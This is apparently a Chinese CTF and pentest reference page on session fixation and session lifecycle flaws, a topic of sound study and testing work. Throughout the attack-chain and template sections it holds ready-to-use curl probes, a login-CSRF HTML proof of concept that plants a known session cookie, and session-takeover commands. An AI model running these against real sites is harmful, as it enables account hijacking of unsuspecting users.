---
title: 会话固定与会话缺陷
categories: ["web"]
topics: ["会话固定", "Session Fixation", "Cookie 注入", "会话生命周期"]
signals: ["Set-Cookie", "PHPSESSID", "sessionid", "JSESSIONID", "remember_me"]
load_when: 登录前后 Set-Cookie 不变、session id 可从 URL/子域/参数控制，或怀疑会话未随登录轮换时
---

# 会话固定与会话缺陷

> **适用版本**：通用 Web / PHP 5.x-8.x / Java Servlet 3.x / Flask 2.x / Express 4.x；CTF 常见于登录、注销、子域、SSO 跳转模块
> **最后更新**：2026-12-06
> **覆盖**：会话固定（Session Fixation）全链路、会话 ID 生成/传递缺陷、注销与并发失效缺陷、session puzzling、配合 XSS/DOM 的固定攻击、CTF 利用套路
> **参考**：OWASP Session Management Cheat Sheet、OWASP WSTG-SESS 系列、PortSwigger Session Fixation 专题

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：**登录成功前后，响应里的 session cookie 值完全一致**。正常实现应在认证成功瞬间重新生成 session id（Java 的 `request.changeSessionId()`、PHP 的 `session_regenerate_id(true)`、Flask 的 `session.regenerate`/自行清空重建、Django 的 `login()` 内部 `cycle_key()`）。不变即存在固定风险。

第二信号：session id 可从**非 Cookie 通道**输入——URL 查询串 `?PHPSESSID=`、路径参数 `/;jsessionid=xxx`、POST body、隐藏表单字段、自定义头 `X-Session-ID`。任一通道可写，攻击者就能把已知 id 塞给受害者。

第三信号：**会话在注销后仍可用**。服务端只删客户端 cookie 而不销毁服务端存储，或只把 `is_logged_in` 置 false 但会话 id 保留。

5 分钟命令清单（bash，手上有目标 URL 时）：

```bash
# 1. 记录登录前 cookie
curl -s -i http://T/login | grep -i '^set-cookie'
# 2. 提交登录，观察是否重新下发 cookie
curl -s -i -c jar.txt -b 'PHPSESSID=knownvalue' \
     -d 'user=a&pass=a' http://T/login | grep -i '^set-cookie'
# 3. 注销后再用旧 cookie 访问受保护页
curl -s -i -b 'PHPSESSID=knownvalue' http://T/admin | head -n 5
# 4. 尝试 URL 注入 session
curl -s -i 'http://T/index.php?PHPSESSID=knownvalue' | grep -i '^set-cookie'
# 5. 校验服务端是否接受任意 id（不存在的 id 是否被“采纳”）
curl -s -i -b 'PHPSESSID=aaaaaaaaaaaaaaaa' http://T/login | grep -i '^set-cookie'
```

| 现象 | 推断 |
| --- | --- |
| 登录响应无 `Set-Cookie`，或 cookie 值与登录前一致 | 会话未轮换 → 固定攻击可行（已验证条件：登录后仅凭该 id 即可访问用户资源） |
| `?PHPSESSID=` 被服务端采纳并写入 cookie | URL 会话传播开启（PHP `session.use_only_cookies=0`） |
| 子域 `Set-Cookie` 未带 `Domain` 却能覆盖父域同名 cookie | 子域 cookie 注入路径 |
| 注销后旧 id 仍返回 200 + 用户数据 | 服务端会话未销毁 |
| 同一 id 在不同功能端点间“串味”，出现他人数据 | session puzzling / 键冲突 |
| cookie 名为 `remember_me` 且值形如 base64 | 可能是持久登录 token，单独分析 |

Triage 分级：**已验证**（能复现登录前后 id 不变）→ 直接进 Step 3 构造受害者链；**需实测**（只在某子域观察到可写 cookie）→ 先做 Step 2 的作用域验证；**仅推测**（仅代码审阅发现未轮换）→ 需构造端到端 PoC。

## 核心知识点

### 1. 会话固定攻击的三个必要条件

固定攻击成立需要同时满足：

1. **攻击者能预设 session id**（URL、cookie 注入、表单字段、子域写入、CORS 可写的端点）；
2. **服务端接受并沿用该 id**（不校验 id 是否由自身签发，或签发后不轮换）；
3. **受害者用该 id 完成认证**（固定点必须有登录动作，否则只能做匿名会话混淆）。

缺任一条则不成立。CTF 里最常见的破法是第 2 条不满足——服务端在登录时强制 `session_regenerate_id`，此时应转去测会话生命周期缺陷（见第 4 节）。

### 2. 会话 ID 生成与传递的实现缺陷

- **弱随机**：PHP `session.entropy_length` 过低、自实现 `md5(uniqid())`、`mt_rand()` 播种可预测、时间戳 + 递增计数。可预测 id 让固定退化为**会话预测**，甚至直接遍历。
- **URL 重写开启**：PHP 的 `session.use_trans_sid=1` 会把 `PHPSESSID` 注入 URL 与表单；Tomcat 的 `;jsessionid=` 路径参数同样可用。日志、Referer、分享链接都会泄露 id。
- **未设 `HttpOnly` / `Secure` / `SameSite`**：`HttpOnly` 缺失使 XSS 可直接读 `document.cookie`；`SameSite` 缺失使跨站请求自动携带 cookie（配合 CSRF）。
- **Cookie 作用域过宽**：`Domain=.example.com` 使任意子域可写同名 cookie，子域 XSS 或子域接管即等于父域会话固定。

### 3. 会话生命周期缺陷

- **注销不销毁**：只 `unset($_COOKIE)` 或前端跳转，服务端 session 文件/内存键仍在，旧 id 继续有效。
- **登录不轮换**：匿名会话升级为认证会话时 id 不变（即经典固定）。
- **权限变更不轮换**：普通用户提权为管理员、完成 2FA、绑定邮箱后 id 不变，攻击者可提前固定再“搭车”获得高权限会话。
- **并发会话无管控**：同一账号允许多会话共存且无设备列表，攻击者可长期驻留；反之若实现“单会话”策略而注销逻辑有洞，会出现旧会话复活。
- **空闲超时与绝对超时缺失**：会话永不过期，被窃取的 id 永久可用。

### 4. session puzzling（会话键冲突）

同一服务端会话存储被多个组件共用，且各组件的**会话键名/写入字段重名**。典型现象：

- 同一 `PHPSESSID` 在不同端点被不同应用读写，A 应用写入的 `user_id` 被 B 应用当作可信身份；
- 框架 A 用 `session['user']`，框架 B 用 `session['username']`，中间层反序列化后互相污染；
- PHP 默认 session 文件按 `sess_<id>` 存储，多个 vhost 共用 `session.save_path` 且未设置 `session.name` 差异，导致跨站会话串用。

CTF 中表现为：用一个低权限账号登录后访问另一个子系统，直接拿到其身份；或通过往 session 写特定键（常配合反序列化）覆盖他人身份字段。

### 5. 配合 XSS / CSRF 的固定与窃取

两种组合路径：

- **固定 + XSS**：攻击者先让受害者浏览器写入已知 session id（子域 cookie 注入、`document.cookie` 写入、`<meta http-equiv=refresh>` 带 `?PHPSESSID=`），受害者登录后攻击者用同一 id 接管。适用于目标站点 `HttpOnly` 关闭的场景。
- **固定 + CSRF**：跨站表单让受害者以攻击者预设的 session id 完成登录（登录 CSRF），随后攻击者获得该会话。
- **反向**：纯 XSS 窃取（`fetch('/api/me')` 或读 cookie）不属于固定，但 CTF 常先固定再 XSS 读，以避免依赖 `HttpOnly` 状态。

### 6. 检测方法论：三态对照

对比 **匿名会话 / 登录后会话 / 注销后会话** 三态的 id 与服务端行为：

| 状态转移 | 期望（安全） | 缺陷表现 |
| --- | --- | --- |
| 匿名 → 认证 | id 变化 | id 不变（固定） |
| 认证 → 提权 | id 变化 | id 不变（权限搭车） |
| 认证 → 注销 | 服务端销毁，旧 id 返回未认证 | 旧 id 仍返回认证数据 |
| 认证 → 并发新登录 | 视策略，通常旧会话保留但可列举 | 无任何会话管理界面 |

## 攻击链与解题流程

### Step 1 — 建立会话三态基线

**目的**：确认是否存在“登录前后 id 不变”这一核心信号，同时记录 cookie 属性（`HttpOnly`/`Secure`/`SameSite`/`Domain`/`Path`/`Expires`）。

**命令**：

```bash
BASE=http://T
rm -f anon.txt auth.txt
echo '--- 匿名 ---'
curl -s -D - -o /dev/null -c anon.txt "$BASE/" | grep -i '^set-cookie'
echo '--- 登录 ---'
curl -s -D - -o /dev/null -b anon.txt -c auth.txt \
     -d 'username=u&password=p' "$BASE/login" | grep -i '^set-cookie'
echo '--- 对比 ---'
grep -v '^#' anon.txt; grep -v '^#' auth.txt
```

**前提**：有可用账号（CTF 通常给了低权限账号；无账号时退化为测 URL 传播与子域注入）。

**失败分支**：
- 无 `Set-Cookie` 且无任何会话标识 → 目标可能用 JWT（转 JWT 缺陷方向），或纯无状态。
- 登录返回 302 但 cookie 未变 → 继续 Step 2 验证服务端是否真的“沿用”了旧 id（有些实现会新建但复用同名值）。
- 多因素/验证码阻断自动化 → 用浏览器手工抓包，或先完成 2FA 再比对。

### Step 2 — 验证攻击者可控通道（可控性验证）

**目的**：确认 session id 是否可以从 Cookie 之外的通道注入，以及服务端是否“采纳”外来 id。

**命令**：

```bash
# URL 参数注入
curl -s -D - -o /dev/null "$BASE/index.php?PHPSESSID=deadbeefdeadbeef" | grep -i '^set-cookie'
# 路径参数（Java/Tomcat）
curl -s -D - -o /dev/null "$BASE/app;jsessionid=DEADBEEF" | grep -i '^set-cookie'
# 头部注入
curl -s -D - -o /dev/null -H 'X-Session-ID: deadbeef' "$BASE/" | grep -i '^set-cookie'
# 直接携带任意 id 访问受保护页，看是否被当作有效会话
curl -s -o /dev/null -w '%{http_code}\n' -b 'PHPSESSID=deadbeefdeadbeef' "$BASE/profile"
```

**前提**：Step 1 已确认 cookie 名（`PHPSESSID`/`JSESSIONID`/`connect.sid`/自定义）。

**判读**：响应 `Set-Cookie` 回显了 `deadbeef` → 服务端**签发并采纳**外来 id，攻击面成立（**已验证**）。响应未回显但后续请求用该 id 能取到同一匿名会话 → 同样成立，只是不重发 cookie。

**失败分支**：服务端为外来 id 重新生成随机值 → 该通道不可用，检查是否存在**其他**通道（子域写入、Cookie 值二次编码、`__Host-` 前缀绕过）。

### Step 3 — 构造受害者链（CSRF 登录 / 子域注入 / XSS 写入）

**目的**：让受害者在攻击者已知的 session id 上完成登录，或直接把自己的会话“送给”攻击者。

**命令**（CSRF 登录页最小 PoC）：

```html
<!-- evil.html：受害者在同一浏览器已访问过 evil，用它把已知 id 固定 -->
<form action="http://T/login" method="POST" id="f">
  <input name="username" value="victim">
  <input name="password" value="victim_pw">
</form>
<script>
  document.cookie = "PHPSESSID=deadbeefdeadbeef; path=/";
  document.getElementById('f').submit();
</script>
```

**前提**：目标登录端点无 CSRF token，或 token 可被跨站读取；cookie 的 `SameSite` 非 `Strict`；受害者会访问攻击者页面并与目标站点处于同一浏览器。

**失败分支**：
- 登录有 CSRF token → 改用 **子域 cookie 注入**（在 `sub.T` 上 `Set-Cookie: Domain=.T`）或 **URL 传播**（把带 `?PHPSESSID=` 的链接发给受害者）。
- `SameSite=Lax` 阻止跨站 POST → 改成顶层导航 GET，或利用同站子域。
- 需要受害者点击 → 用短链/开放重定向把 payload 隐藏在合法域下。

### Step 4 — 会话接管与横向

**目的**：用固定的 id 直接以受害者身份访问。

**命令**：

```bash
# 攻击者侧，登录后无需任何凭据
curl -s -b 'PHPSESSID=deadbeefdeadbeef' "$BASE/profile" | head -n 20
curl -s -b 'PHPSESSID=deadbeefdeadbeef' "$BASE/api/me"
```

**前提**：Step 3 已让受害者在该 id 上登录（或受害者本就使用该 id 登录）。

**失败分支**：
- 返回登录页 → 服务端在登录时轮换了 id，固定链断（记录为“**已修复该点**”，转 Step 5 会话生命周期）。
- 返回 403 但页面骨架正常 → 可能需要二次头（`X-Requested-With`、`Referer`）才能命中业务逻辑。

### Step 5 — 会话生命周期缺陷兜底（注销/提权/并发）

**目的**：当固定链被轮换阻断时，转向生命周期缺陷，通常仍能拿到等效效果。

**命令**：

```bash
# a) 注销后旧 id 是否失效
curl -s -o /dev/null -w '%{http_code}\n' -b auth.txt "$BASE/logout"
curl -s -o /dev/null -w '%{http_code}\n' -b auth.txt "$BASE/profile"
# b) 提权/改密后旧 id 是否仍有权
curl -s -b auth.txt -d 'role=admin' "$BASE/api/profile/update"
curl -s -b auth.txt "$BASE/admin"
# c) 并发会话：同一账号两处登录，观察旧会话是否被杀
curl -s -D - -o /dev/null -c auth2.txt -d 'username=u&password=p' "$BASE/login" | grep -i '^set-cookie'
curl -s -o /dev/null -w '%{http_code}\n' -b auth.txt "$BASE/profile"
```

**前提**：拥有一个可登录账号，且已确认 cookie（`auth.txt` 为 Netscape 格式 cookie jar）。

**失败分支**：注销返回 200 且旧 id 立即 302 → 该点安全；转查“改密后旧会话是否失效”（常被忽略，是 CTF 高频得分点）。

## 常见变体与绕过

- **子域 cookie 注入**：`sub.T` 存在任意 `Set-Cookie`（如某个调试端点、UGC 头像域、`*.T` 的第三方托管），设置 `Domain=.T` 覆盖父域 session cookie。绕过 `__Host-` 前缀需注意：`__Host-` 强制 `Secure` + 无 `Domain`，不能被子域覆盖，此时改用路径作用域或 URL 传播。
- **session id 双重提交**：服务端同时读 cookie 与 body 字段，且 body 优先。攻击者只需控制表单字段。
- **Cookie 名后缀混淆**：PHP 允许 `PHPSESSID[]=x` 数组形式；某些 WAF 只校验 `PHPSESSID=`。
- **固定 + 登录 CSRF**：无需受害者点击登录，跨站自动提交即可。若登录使用 GET（少见但存在），用 `<img src>` 即可。
- **固定 + 开放重定向**：`/login?next=//evil` 把 token 带到攻击者域，间接泄露。
- **会话预测**：id 为 `md5(time())`、`base64(user_id:timestamp)` 等可推导格式，直接计算下一个合法 id。
- **session puzzling 三段式**：低权限应用写入会话 → 中间件不做隔离 → 高权限应用读取同一键。CTF 常见于“多应用共享 Redis session”。
- **Cookie  tossing / 同名多 cookie**：发送两个同名 cookie，不同组件取不同（前者/后者），造成鉴权旁路。
- **JSESSIONID 路径参数**：`/admin;jsessionid=X` 绕过基于 URL 的访问控制规则（部分 WAF/中间件只看路径段）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.68+ / 8.x | 手工三态对比、cookie jar 管理 |
| Burp Suite | 2023.x+ | 拦截登录、Cookie 篡改、Repeater 对比 |
| ffuf | 2.1.0 | 端点发现、session 参数名枚举 |
| Python | 3.9+ | 自动化三态检测脚本 |
| requests | 2.28+ | 脚本内会话管理 |
| Playwright | 1.40+ | 需要 JS 执行/XSS 固定链时 |

### 模板 1：三态会话轮换检测（Python）

```python
#!/usr/bin/env python3
# 用途：检测 匿名 -> 登录 -> 注销 三态下 session id 是否轮换/失效
# 用法：python3 sess_check.py http://target/ /login username password
import sys, re, requests

base, login_path, user, pwd = sys.argv[1:5]
s = requests.Session()
r1 = s.get(base)                      # 匿名
anon = dict(s.cookies)
r2 = s.post(base.rstrip('/') + login_path, data={'username': user, 'password': pwd})
auth = dict(s.cookies)

same = anon == auth and anon != {}
print(f"[匿名] {anon}")
print(f"[认证] {auth}")
print(f"[轮换] {'否 <-- 固定风险' if same else '是'}")

# 注销后旧 cookie 是否仍有效
old = dict(auth)
s.get(base.rstrip('/') + '/logout')
r3 = requests.get(base.rstrip('/') + '/profile', cookies=old)
print(f"[注销后旧id] {r3.status_code} len={len(r3.text)}")
if r3.status_code == 200 and user.encode() in r3.content:
    print("[结论] 注销未销毁服务端会话 <-- 已验证")
```

### 模板 2：URL/session 注入通道探测（bash）

```bash
#!/usr/bin/env bash
# 用途：枚举 session id 的可控输入通道
BASE="$1"; NAME="${2:-PHPSESSID}"; VAL=deadbeefdeadbeef
probe() { echo "== $1"; curl -s -D - -o /dev/null "$2" | grep -i '^set-cookie' || echo '  (无 Set-Cookie)'; }
probe "URL 查询串"   "$BASE/?$NAME=$VAL"
probe "POST body"    "$BASE/" # 需另加 -d "$NAME=$VAL"
probe "路径参数"     "$BASE/;jsessionid=$VAL"
probe "自定义头"     "$BASE/" # 需另加 -H "X-Session-ID: $VAL"
probe "Cookie 前缀"  "$BASE/" # 需另加 -b "$NAME=$VAL"
# 直接带 id 访问敏感页，200 且含用户数据即“采纳”
curl -s -o /dev/null -w '带已知id访问 /profile => %{http_code}\n' -b "$NAME=$VAL" "$BASE/profile"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把“cookie 值不变”直接当成固定成立 | 报告写了严重漏洞，实际服务端内部已换 id（仅复用同名值） | 用一个全新匿名 id 走登录，随后用**旧匿名 id** 访问；能拿到数据才算成立 |
| 只在 `HttpOnly` 开启时试 XSS 读写 cookie | 误判“XSS 无法固定” | 改为服务端固定通道（URL/子域/表单）验证，与 `HttpOnly` 无关 |
| 忽略 cookie 的 `Domain=.T` | 子域测试通过但父域未生效 | 用父域 URL 请求，检查请求头实际携带的 cookie 名与值 |
| 注销测试只用同一个 `requests.Session()` | 客户端清了 cookie，误判“已销毁” | 手工保存旧 cookie 字符串，注销后用裸 `cookies=` 重放 |
| 用已失效账号测并发 | 两处登录都被拒，误判无缺陷 | 先用单点登录确认凭据有效，再做并发 |
| 把 JWT `jti` 不变当成会话固定 | 分析方向错 | 检查是否存在服务端 session 存储（`connect.sid`、`sess_` 文件），无存储则不是固定问题 |
| 未区分“固定”与“预测” | 结论混淆 | 若 id 可由时间/用户 id 推导，归为预测；需服务端接受外部值为固定 |
| 忘记 `SameSite` 对 CSRF 链的影响 | PoC 在自己浏览器能跑，受害者不能 | 用两个不同站点域（非同站）复现，或检查 `Set-Cookie` 的 `SameSite` 属性 |

## 进阶方向

- **会话存储攻击面**：PHP `session.save_path` 可写 → 反序列化/文件包含；Redis 会话未鉴权 → 直接改他人会话；共享 session 文件的 vhost 隔离缺失。
- **会话与 SSO 的交互**：OIDC 的 `state`/`nonce` 未绑定会话 → 登录 CSRF；SAML `RelayState` 可控；单点登录登出（SLO）未广播导致其他 SP 会话存活。
- **多标签页竞态**：注销与其他请求并发时的 TOCTOU，可能出现“已注销但仍完成一次敏感操作”。
- **会话固定 + 缓存投毒**：把带 `?PHPSESSID=` 的 URL 投进 CDN 缓存，所有访问者共享同一会话（极端但真实存在）。
- **框架默认值审计**：Spring Security 默认 `changeSessionId`、Django 默认 `cycle_key`、Laravel 默认 `regenerate`——先确认默认是否被业务代码覆盖。

## 参考来源

1. OWASP Session Management Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html（访问于 2026-12-06）
2. OWASP WSTG - Session Management Testing — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/（访问于 2026-12-06）
3. PortSwigger - Session token vs session fixation — https://portswigger.net/web-security/authentication/other-mechanisms（访问于 2026-12-06）
4. OWASP Session fixation — https://owasp.org/www-community/attacks/Session_fixation（访问于 2026-12-06）
5. CWE-384: Session Fixation — https://cwe.mitre.org/data/definitions/384.html（访问于 2026-12-06）
6. CWE-613: Insufficient Session Expiration — https://cwe.mitre.org/data/definitions/613.html（访问于 2026-12-06）
7. PHP session.configuration 手册 — https://www.php.net/manual/en/session.configuration.php（访问于 2026-12-06）
8. PortSwigger Research - Cookie tossing and sibling domain hijacking — https://portswigger.net/research（访问于 2026-12-06）
9. MDN Set-Cookie 参考（SameSite/Domain/__Host- 前缀） — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie（访问于 2026-12-06）
